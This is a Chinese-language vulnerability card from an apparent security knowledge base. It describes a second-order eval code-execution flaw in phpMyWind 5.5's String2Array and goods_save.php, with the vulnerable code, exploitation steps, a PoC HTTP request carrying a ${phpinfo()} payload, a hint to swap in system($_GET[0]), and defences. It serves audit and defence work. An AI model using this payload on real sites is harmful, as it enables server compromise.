---
id: web-php-rce-phpmywind-string2array-attrstr-eval-attrid
title: phpMyWind 5.5 String2Array eval 二阶代码执行：后台 goods_save 把未过滤的 attrid[]/attrvalue[] 拼成 array 字符串存入 attrstr，goodsshow.php / goods_update.php 调 String2Array eval，attrid[] 填 1|{${phpinfo()}} 触发
type: scenario
domain: web
path: web/php/rce
technique: phpmywind-string2array-attrstr-eval-attrid
tags:
- php
- cms
- phpmywind
- eval
- rce
- code-audit
- second-order
- database
- string-interpolation
affected_versions: phpMyWind 5.5
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1380
  verified_at: '2026-12-18T22:01:59+08:00'
  notes: 已对照原文及图01/03/04/05核对：String2Array @eval("\$array = $data;")（common.func.php 554-559）、仅 goodsshow.php 与 admin/goods_update.php 两处 $rowattr=String2Array($row['attrstr']) 调用、goods_save.php 103-117 行 attrid/attrvalue 未过滤拼 attrstr、payload attrid[]=1|{ ${phpinfo()} }、后台商品页 phpinfo 截图均一致；affected_versions=phpMyWind 5.5 取自原文标题；无 CVE。
url: /docs/web/php/rce/web-php-rce-phpmywind-string2array-attrstr-eval-attrid/
draft: false
kb_aliases:
- phpMyWind String2Array
- phpMyWind 代码执行
- String2Array eval
- attrstr eval 注入
- 商品属性 attrid 注入
- attrid[] {${phpinfo()}}
- phpMyWind 二阶 RCE
---

## 一句话结论

phpMyWind 5.5 的 `include/common.func.php` 里 `String2Array($data)` 直接 `@eval("\$array = $data;")`；该函数的实参来自商品表 `attrstr` 字段，而 `admin/goods_save.php` 把 POST 的 `attrid[]` / `attrvalue[]` 未做任何过滤就拼成 `array("attrid"=>"attrvalue", ...)` 字符串入库。后台保存商品时提交 `attrid[]=1|{${phpinfo()}}`、`attrvalue[]=1`，之后访问前台 `goodsshow.php` 或在后台 `goods_update.php` 打开该商品，`String2Array($row['attrstr'])` 会把 `array("1|{${phpinfo()}}"=>"1")` 送进 eval——双引号字符串里的 `${phpinfo()}` 复杂语法被求值，代码执行。

## 原理

- **Sink**：`include/common.func.php`（原文 554–559 行）：
  ```php
  function String2Array($data)
  {
      if($data == '') return array();
      @eval("\$array = $data;");
      return $array;
  }
  ```
  `$data` 被原样拼进 eval 的 PHP 源码 `$array = <data>;`。
- **调用点**：全局搜 `String2Array(` 只有两处调用——`/goodsshow.php` 与 `/admin/goods_update.php`，均为 `$rowattr = String2Array($row['attrstr']);`，即对数据库里商品 `attrstr` 字段的内容做 eval。
- **写入点**：`admin/goods_save.php` 103–117 行，从 POST 数组 `attrid` / `attrvalue` 拼字符串：
  ```php
  if(is_array($attrid) && is_array($attrvalue)) {
      $attrstr .= 'array(';
      ...
      $attrstr .= '"'.$attrid[$i].'"=>'.'"'.$attrvalue[$i].'"';
      ...
      $attrstr .= ');';
  }
  ```
  `attrid` / `attrvalue` 的元素未做任何过滤（原文“这两个字段都可以”），拼出的 `attrstr` 形如 `array("k"=>"v",...);`，存进商品记录。
- **为什么是“有限制”的代码执行**：eval 的 `$data` 必须是合法 PHP 表达式（`array(...);`），不能随意带 `;` 和函数调用语句；但数组元素值是双引号字符串，而 PHP 双引号字符串的复杂插值语法 `${...}` 在字符串求值阶段就会执行其中的表达式。`attrid[]=1|{${phpinfo()}}` 使 attrstr 变为 `array("1|{${phpinfo()}}"=>"1");`，eval 时双引号串 `"1|{${phpinfo()}}"` 中的 `${phpinfo()}` 被求值 → 执行 `phpinfo()`。不需要闭合引号、不需要分号。
- **二阶**：恶意数据先入库，触发请求（访问商品页）本身参数正常；`goodsshow.php` 在前台即可触发，`admin/goods_update.php` 在后台触发（原文截图在后台页面看到 phpinfo）。由于入口在后台，原文又用 CSRF 让管理员代为保存（见关联卡）。

## 触发条件

- phpMyWind 5.5；能保存商品（后台会话，或借 CSRF 诱导管理员提交 `admin/goods_save.php`）。
- `include/common.func.php` 的 `String2Array` 存在且 PHP 未禁用 `eval`（默认）。
- 触发：访问前台 `goodsshow.php`（对应商品 id）或在后台 `goods_update.php` 打开该商品。
- 商品表 `attrstr` 列长度足够（payload 很短）。

## 利用步骤

1. 通过后台（或 CSRF）向 `admin/goods_save.php` 提交商品：`action=add`，填好 classid/typeid/brandid/title 等必填字段，并加 `attrid[]=1|{${phpinfo()}}`、`attrvalue[]=1`。
2. 保存后数据库里 `attrstr` = `array("1|{${phpinfo()}}"=>"1");`。
3. 前台访问 `goodsshow.php?id=<商品 id>`（或后台 `goods_update.php` 打开该商品）→ `String2Array($row['attrstr'])` → eval → phpinfo。原文在后台商品页看到 phpinfo 输出。
4. 把 `phpinfo()` 换成 `system($_GET[0])` 之类；注意仍要放在双引号字符串内、保持数组字面量语法完整。

## PoC

```text
POST /phpmywind_5.5/admin/goods_save.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

classid=12&typeid=10&brandid=-1&title=test&attrvalue[]=1&attrid[]=1|{${phpinfo()}}&attrvalue[]=1&attrid[]=2&payfreight=1&marketprice=1&salesprice=1&goodsid=121&weight=1&integral=0&action=add&cid=
```

保存后触发时 eval 的等价代码：

```php
$array = array("1|{${phpinfo()}}"=>"1");
```

（完整字段见 CSRF 卡；访问 `goodsshow.php?id=<新商品>` 或 `admin/goods_update.php` 触发。）

## 变体与关联

- 同 sink（数据库字段拼进 eval）的其它 CMS：`web-php-rce-lmxcms-sqlset-collect-array-eval`（lmxcms 后台改采集规则 array 字段 → 采集测试 eval）。
- 双引号 `${...}` 复杂语法本身：`web-php-rce-double-quoted-complex-syntax-interpolation-eval-injection`、`web-php-rce-eval-complex-variable-syntax-addslashes-regex-bypass`。
- 入口在后台、可借 CSRF 让管理员代为提交：`web-generic-csrf-phpmywind-goods-save-admin-save-no-token`。
- 同 CMS 其它链：`web-php-phpmywind-admin-update-filename-arbitrary-file-read`、`web-php-rce-phpmywind-ajax-updataauth-writef-auth-cache-webshell`、`web-php-rce-phpmywind-webconfig-number-varvalue-config-cache-injection`。
- 变体：`attrid` 或 `attrvalue` 任一数组元素都未过滤（原文“这两个字段都可以”），注入点可放在任一字符串位。

## 检测与防御

- 修复：禁止对数据库内容 `eval`；`String2Array` 改用 `json_decode`/白名单解析；`goods_save` 对 `attrid`/`attrvalue` 做类型与字符白名单。
- 检测：请求的 `attrid[]`/`attrvalue[]` 含 `{${`、`$`、`(`、`phpinfo` 等特征；数据库 `attrstr` 出现函数调用样式；审计所有 `eval(` 参数的数据来源。
- 加固：`disable_functions` 禁用 system/exec 等只能降低危害（phpinfo 仍可执行）；后台接口加 CSRF token。
